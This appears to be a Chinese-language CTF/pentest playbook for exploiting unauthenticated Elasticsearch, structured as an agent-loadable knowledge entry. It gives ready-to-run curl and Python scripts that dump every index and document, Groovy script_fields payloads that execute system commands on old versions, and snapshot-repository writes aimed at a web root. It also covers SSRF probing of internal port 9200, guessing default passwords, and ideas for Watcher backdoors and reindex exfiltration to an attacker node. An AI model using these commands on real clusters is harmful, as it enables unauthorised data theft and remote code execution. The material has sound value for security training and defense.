---
title: Elasticsearch 未授权访问利用
categories: ["web"]
topics: ["Elasticsearch 未授权", "Groovy 脚本注入", "snapshot 路径写入", "9200 端口探测"]
signals: ["_cat/indices", "you know, for search", "script_fields", "9200"]
load_when: 遇到 9200/9300 可直连、响应含 Elasticsearch cluster 特征、或 SSRF 可打内网 9200 时
---

# Elasticsearch 未授权访问利用

> **适用版本**：Elasticsearch 1.x – 8.x（Groovy 动态脚本默认开启止于 2.x；5.x 起默认 sandbox 化；8.x 起默认开启安全）
> **最后更新**：2026-12-06
> **覆盖**：信息收集 API、脚本注入历史与现状、snapshot 路径写入、7.x/8.x 默认安全差异、SSRF 场景探测
> **参考**：Elasticsearch 官方 Security 文档、8.0 breaking changes、CVE-2015-1427 / CVE-2015-3337

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`GET /` 返回 JSON 中含 `"tagline" : "You Know, for Search"`，或 `GET /_cat` 返回纯文本列表。

5 分钟命令清单（bash）：

```bash
# 1. 根路径确认产品与版本
curl -s http://target:9200/ | jq .
# {"name":"node-1","cluster_name":"elasticsearch","version":{"number":"7.10.2",...},"tagline":"You Know, for Search"}

# 2. 集群与节点
curl -s http://target:9200/_cat/nodes?v
curl -s http://target:9200/_cluster/health?pretty
curl -s http://target:9200/_nodes?pretty | jq '.nodes[].http.publish_address'

# 3. 索引与文档
curl -s http://target:9200/_cat/indices?v
curl -s "http://target:9200/_search?pretty&size=5"

# 4. 敏感配置（部分版本支持）
curl -s http://target:9200/_nodes/settings?pretty
curl -s http://target:9200/_cluster/settings?pretty

# 5. 是否开启了安全
curl -s -o /dev/null -w "%{http_code}\n" http://target:9200/_security/_authenticate
```

| 现象 | 推断 |
| --- | --- |
| `GET /` 直接返回版本 JSON | 完全未授权，可继续所有 API |
| `401 Unauthorized` + `WWW-Authenticate: Basic` | 7.x 开启了 xpack security，需凭据 |
| `security_exception` 且含 `missing authentication credentials` | security 开启但集群可探测，可尝试弱口令 |
| `_cat/indices` 返回空但 200 | 实例存活，可能无索引或当前用户受限 |
| 9200 关闭、9300 开放 | 9300 是节点间 TCP 协议，非 HTTP，不能直接打 REST |
| 返回 `{"error":{"root_cause":[{"type":"index_not_found_exception"...` | 服务存活，尝试列索引或猜索引名 |

## 核心知识点

### 未授权下的信息收集面

未授权时暴露的 API 远比想象中多，按价值排序：

1. `/_cat/indices?v`、`/_cat/aliases`、`/_cat/shards` —— 索引清单，直接暴露业务数据结构。
2. `/_search?size=1000` —— 全量拉文档，常见泄露字段：`password`、`token`、`phone`、`id_card`。
3. `/_nodes?pretty` —— 节点主机名、IP、JVM 参数、插件列表、数据路径 `path.data`。
4. `/_nodes/settings` —— 可能的 `path.repo`、`discovery.seed_hosts`（内网拓扑）。
5. `/_cluster/settings` —— 集群级别动态配置。
6. `/_cat/plugins`、`/_cat/segments` —— 判断是否装了 `x-pack`、`analysis-ik` 等。
7. `/_scripts`、`/_snapshot` —— 脚本与仓库定义，是后续写入利用的入口。

配合 `jq` 做字段抽取比肉眼翻 JSON 高效得多：

```bash
curl -s "http://target:9200/_search?size=500&pretty" | jq '.hits.hits[]._source'
```

**已验证**：7.x 默认无认证时以上全部可达；**需实测**：开启 basic 认证后 `/_cat/*` 是否被完全拦截（多数配置下 401）。

### Groovy / MVEL 脚本注入历史

Elasticsearch 早期允许在查询中直接执行脚本，`script_fields` 是最经典的入口：

```
POST /_search
{
  "size": 1,
  "script_fields": {
    "x": { "script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getInputStream().getText()" }
  }
}
```

- **1.4 以前（MVEL）**：`CVE-2015-1427` 前身，MVEL 表达式可调用任意方法。
- **1.4 – 2.x（Groovy 动态脚本默认开启）**：`CVE-2015-1427`，`script_fields` 中 Groovy 可直接 `new ProcessBuilder(...)`。默认 `script.groovy.sandbox.enabled: false`。
- **2.x 之后**：默认切换到 `painless`，且 sandbox 白名单限制 `java.lang.Runtime`；动态脚本默认 `script.inline: sandbox`（5.x 起 `script.allowed_types`）。
- **5.x+**：`script.allowed_types: inline` 需显式开启，且需在 `elasticsearch.yml` 配置。未授权场景下基本不可用。

判定路径：拿到版本号后对照上表。1.x/2.x 直接尝试 exec，5.x+ 转向「文件写入」或「数据窃取」路线，别再浪费时间在脚本上。

**已验证**：2.x 及以下 Groovy RCE 可用（需 `script.groovy.sandbox.enabled: false`，为默认值）；**仅推测**：某些自定义插件重新打开了 inline 脚本。

### snapshot 路径写入

Elasticsearch 支持注册 snapshot repository 并执行快照，部分版本在 `path.repo` 未设置时允许任意路径。利用链：

1. `PUT /_snapshot/evil` 注册一个 `type: fs`、`location: /var/www/html` 的仓库；
2. `PUT /_snapshot/evil/snap1?wait_for_completion=true` 触发快照，ES 会在该目录下生成 `indices/`、`meta-*.dat` 等文件；
3. 文件内容为二进制 + JSON 元数据，**不能直接当 webshell**。

因此 snapshot 写入主要价值是：

- **路径探测**：注册成功/失败可判定目录是否存在与可写（报错 `repository_verification_exception` vs `InvalidIndexNameException`）。
- **写可控内容**：若同时能创建索引文档，且快照包含该索引，则文档内容（JSON）会落进快照文件，可构造 JSP/ASP 兼容片段（前缀为二进制，多数 Web 容器不解析）。
- **覆盖文件**：部分版本快照会写入 `meta-<uuid>.dat`，文件名不可控，难以直接覆盖目标文件。

**需实测**：`path.repo` 未设置时 7.x 会拒绝注册（`repository_exception: location [/var/www/html] doesn't match any of the locations specified by path.repo`），6.x 及更早宽松得多。

### 7.x / 8.x 默认安全差异

| 维度 | 7.x（7.0–7.16） | 7.17 LTS | 8.x |
| --- | --- | --- | --- |
| 默认认证 | 关闭（free 版无 security） | 关闭，但提供 `elastic` 用户引导 | **首次启动自动开启 TLS + 密码** |
| 传输层 TLS | 需手配 | 需手配 | 默认开启 |
| HTTP TLS | 需手配 | 需手配 | 默认开启（自签 CA） |
| `_security` API | 需 basic 许可 | 需 basic 许可 | 默认可用 |
| 匿名访问 | 可 | 可 | 默认拒绝 |

实战含义：8.x 若未按引导取到 `elastic` 密码，基本打不动 HTTP API；但若管理员用 `xpack.security.enabled: false` 关闭（常见于内网），则回到 7.x 的未授权状态。7.17 与 8.x 的 `elastic` 初始密码在首次启动日志里，若日志泄露（LFI/日志服务）可直接拿。

### 经 SSRF 访问 9200 的探测与利用

SSRF 场景下目标未必回显完整 body，探测要点：

```bash
# 盲打：用响应时间与状态码判断
curl -s "http://victim/fetch?url=http://127.0.0.1:9200/"                 # 200 + JSON
curl -s "http://victim/fetch?url=http://127.0.0.1:9200/_cat/indices"     # 200 + 文本

# 无回显时用 DNSlog / 时间差
curl -s "http://victim/fetch?url=http://127.0.0.1:9200/_search?q=1"
# 若 SSRF 只允许 http 且回显被过滤，尝试错误信息泄露：
curl -s "http://victim/fetch?url=http://127.0.0.1:9200/不存在索引/_search"
# 返回 index_not_found_exception 即证明 9200 存活
```

关键差异：ES 对未匹配路由返回 `{"error":"no handler found for uri [...] and method [GET]"}`，可作为强指纹；而其他服务多返回 404 HTML。SSRF 若支持 `POST` 且可控 body，可直接发 `_search` 做数据外带；若仅 GET，用 `_search?q=*&size=100` 走 query string。

## 攻击链与解题流程

### Step 1：指纹与版本确认

**目的**：锁定版本，决定走脚本注入还是数据窃取。

**命令**：

```bash
curl -s http://target:9200/ | jq -r '.version.number, .tagline'
curl -s http://target:9200/_cat/plugins?v
```

**前提**：9200 可直连或有 SSRF 回显。

**失败分支**：401 → 尝试 `elastic:changeme`、空密码、`admin:admin`；连接被拒 → 换 9200 的 TLS 端口 9243，用 `curl -k https://target:9243/`；返回非 ES 指纹 → 可能是 OpenSearch，`/_cat/plugins` 会显示 `opensearch-*`，利用路径类似但脚本 API 不同。

### Step 2：拉取索引与文档

**目的**：找到 flag、凭据、内网信息。

**命令**：

```bash
curl -s "http://target:9200/_cat/indices?v"
curl -s "http://target:9200/<index>/_search?size=1000&pretty"
curl -s "http://target:9200/_search?q=flag&size=50&pretty"
```

**前提**：未授权或已知凭据。

**失败分支**：索引为空 → 用 `_all` 通配或 `/_search?q=*`；返回 `all shards failed` → 索引可能被 close，`POST /<index>/_open` 后再查；文档被 `_source: false` 隐藏 → 尝试 `_doc/<id>` 单条取，或用 `_msearch`。

### Step 3：脚本注入尝试（仅低版本）

**目的**：在 1.x/2.x 上直接命令执行。

**命令**：

```
POST /_search?pretty
{"size":1,"script_fields":{"c":{"script":"java.lang.Runtime.getRuntime().exec('id')"}}}
```

或 MVEL 语法 `{"script":"java.lang.Math.class.forName(\"java.lang.Runtime\")..."}`。

**前提**：版本 <= 2.x，且 `script.groovy.sandbox.enabled: false`（默认）。

**失败分支**：`scripts of type [inline], operation [search] and lang [groovy] are disabled` → 沙箱已开，放弃脚本路线；`Variable [java] is not defined` → 语法被 painless 拒绝，改用 `_scripts` 存储脚本或转 Step 4。

### Step 4：snapshot 仓库路径写入

**目的**：判定可写路径，或往 Web 目录落文件。

**命令**：

```bash
curl -X PUT "http://target:9200/_snapshot/evil" -H 'Content-Type: application/json' -d '{
  "type": "fs", "settings": { "location": "/var/www/html", "compress": false }
}'
curl -X PUT "http://target:9200/_snapshot/evil/s1?wait_for_completion=true"
```

**前提**：`path.repo` 未限制或包含目标路径；版本 <= 6.x 更宽松。

**失败分支**：`doesn't match any of the locations specified by path.repo` → 该路径不在白名单，用报错枚举白名单（错误信息有时会回显允许的路径）；`repository_verification_exception` → 目录不可写或权限不足，换 `/tmp`、`/var/lib/elasticsearch`。文件落地后访问 Web 路径确认是否可解析。

### Step 5：SSRF 链式利用

**目的**：无直连时经 HTTP 服务打内网 ES。

**命令**：

```bash
curl -s "http://victim/proxy?url=http://10.0.0.5:9200/_cat/indices?v"
curl -s "http://victim/proxy?url=http://10.0.0.5:9200/_search?q=password&size=10"
```

**前提**：存在 SSRF 且允许访问内网、有回显或可盲注。

**失败分支**：回显被过滤 → 用 `_search` 的 `q` 参数做布尔盲注（`q=field:value` 命中与否改变响应长度）；只允许特定域名 → 用 DNS rebinding 或 302 跳转绕过；协议白名单仅 http → ES 全 REST 走 http，天然适配。

## 常见变体与绕过

| 变体 | 说明 | 可用性 |
| --- | --- | --- |
| OpenSearch | `_cat/plugins` 显示 `opensearch-*`，`_plugins/_security` 前缀 | 利用路径类似，脚本 API 改为 `_scripts` + painless |
| 只读角色 | 未授权但被 ACL 限制为 `read` | `_search` 仍可用，聚焦数据窃取 |
| 索引被关闭 | `_cat/indices` 显示 `close` | `POST /<index>/_open` 后查询（需 manage 权限） |
| `_source` 排除敏感字段 | 文档回显缺字段 | `_doc/<id>` 单条取、或用 `script_fields` 回填 |
| 存在 ILM / 别名 | 真实索引名被别名遮蔽 | `/_cat/aliases?v` 展开真实索引 |
| 只开 9300 | 节点间协议 | 需构造 transport 客户端，纯 HTTP 打不动 |
| 8.x 但 security 关闭 | `xpack.security.enabled: false` | 回到未授权状态，可完全利用 |
| 反向代理只暴露 `/_search` | 路径被限 | 尝试 `/_search?index=_all` 或 `?path=_cat/indices` 绕过前缀匹配 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 7.68+ | 全部 REST 交互 |
| jq | 1.6+ | JSON 抽取与字段筛选 |
| elasticsearch-py | 7.x/8.x | 批量拉取与写入 |
| nuclei | 3.x | `http/technologies/elasticsearch` 模板批量指纹 |
| es-checker | 最新 | 一键未授权检测与信息收集 |

### 模板 A：一键信息收集（bash）

```bash
#!/bin/bash
# usage: ./es_recon.sh <host:port>
T=${1:-127.0.0.1:9200}
B="http://$T"
echo "[*] version:";  curl -s "$B/" | jq -r '.version.number'
echo "[*] health:";   curl -s "$B/_cluster/health?pretty" | jq -r '.status'
echo "[*] nodes:";    curl -s "$B/_cat/nodes?v"
echo "[*] indices:";  curl -s "$B/_cat/indices?v"
echo "[*] plugins:";  curl -s "$B/_cat/plugins?v"
echo "[*] sample:";   curl -s "$B/_search?size=3&pretty" | jq '.hits.hits[]._source'
echo "[*] settings:"; curl -s "$B/_nodes/settings?pretty" | jq '.nodes[].settings.path'
```

### 模板 B：批量拉取文档（Python）

```python
import requests, json
BASE = "http://127.0.0.1:9200"

def indices():
    r = requests.get(f"{BASE}/_cat/indices?format=json", timeout=5)
    r.raise_for_status()
    return [i["index"] for i in r.json()]

def dump(index, size=2000):
    r = requests.get(f"{BASE}/{index}/_search",
                     params={"size": size, "pretty": "false"}, timeout=10)
    if r.status_code != 200:
        print(f"[skip] {index}: {r.status_code} {r.text[:120]}")
        return
    for hit in r.json()["hits"]["hits"]:
        src = hit.get("_source", {})
        print(json.dumps({"idx": index, "id": hit["_id"], "src": src},
                         ensure_ascii=False))

if __name__ == "__main__":
    for idx in indices():
        dump(idx)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 9300 当 HTTP 打 | `curl` 挂起或返回乱码 | `_cat` 走 9200；9300 需 transport 客户端 |
| 8.x 无密码直连 | 401 + TLS 错误 | 加 `-k` 走 https，或确认 `xpack.security.enabled` |
| 以为所有版本都能 Groovy | painless 报 `Variable [java] is not defined` | 先取版本号，2.x 以下才尝试 exec |
| snapshot 写成 shell 当 webshell | 访问得到乱码或 400 | 快照文件是二进制，需 `compress:false` 且目标容器容忍前缀 |
| `_cat` 返回 200 但空 | 误判为无索引 | 用 `/_cat/indices?v`（含 `?v`）确认列头，空表也有列头 |
| SSRF 无回显就放弃 | 无法确认 9200 存活 | 用 `index_not_found_exception` 与 `no handler found` 指纹盲判 |
| OpenSearch 当 ES 打 | `_security` 路径 404 | 看 `_cat/plugins` 是否有 `opensearch`，改走 `_plugins/_security` |
| 忘记 `Content-Type` | `PUT /_snapshot` 返回 406 | 加 `-H 'Content-Type: application/json'` |

## 进阶方向

1. **Painless 逃逸研究**：白名单 `java.lang.Runtime` 被封，但 `java.lang.ProcessBuilder`、反射链、`ScriptDocValues` 类型混淆是长期研究面，关注 `elasticsearch painless sandbox bypass` 新披露。
2. **Snapshot 供应链**：若能写入 `path.repo` 指向的目录，可构造恶意快照，诱导管理员恢复后触发索引模板注入。
3. **Watcher / Alerting**：`x-pack` 的 watcher 支持 `webhook` 与 `script`，配置后可形成持久化后门。
4. **跨集群搜索（CCS）**：`_search` 的 `index: "remote:index"` 可让 ES 主动发起外连，用于 SSRF 或探测内网其他 ES。
5. **Reindex 数据外带**：`POST /_reindex` 支持 `remote` source，可把数据推到攻击者控制节点。

## 参考来源

1. Elasticsearch Security — https://www.elastic.co/guide/en/elasticsearch/reference/current/security-settings.html（访问于 2026-12-06）
2. Elasticsearch 8.0 Breaking Changes — https://www.elastic.co/guide/en/elasticsearch/reference/8.0/breaking-changes-8.0.html（访问于 2026-12-06）
3. CVE-2015-1427 — https://nvd.nist.gov/vuln/detail/CVE-2015-1427（访问于 2026-12-06）
4. CVE-2015-3337 — https://nvd.nist.gov/vuln/detail/CVE-2015-3337（访问于 2026-12-06）
5. Snapshot Repository API — https://www.elastic.co/guide/en/elasticsearch/reference/current/snapshots-register-repository.html（访问于 2026-12-06）
6. Cat APIs — https://www.elastic.co/guide/en/elasticsearch/reference/current/cat.html（访问于 2026-12-06）
7. HackTricks Elasticsearch — https://book.hacktricks.xyz/network-services-pentesting/9200-pentesting-elasticsearch（访问于 2026-12-06）
8. Scripting in Elasticsearch — https://www.elastic.co/guide/en/elasticsearch/reference/current/modules-scripting.html（访问于 2026-12-06）
9. OpenSearch Security — https://opensearch.org/docs/latest/security/（访问于 2026-12-06）
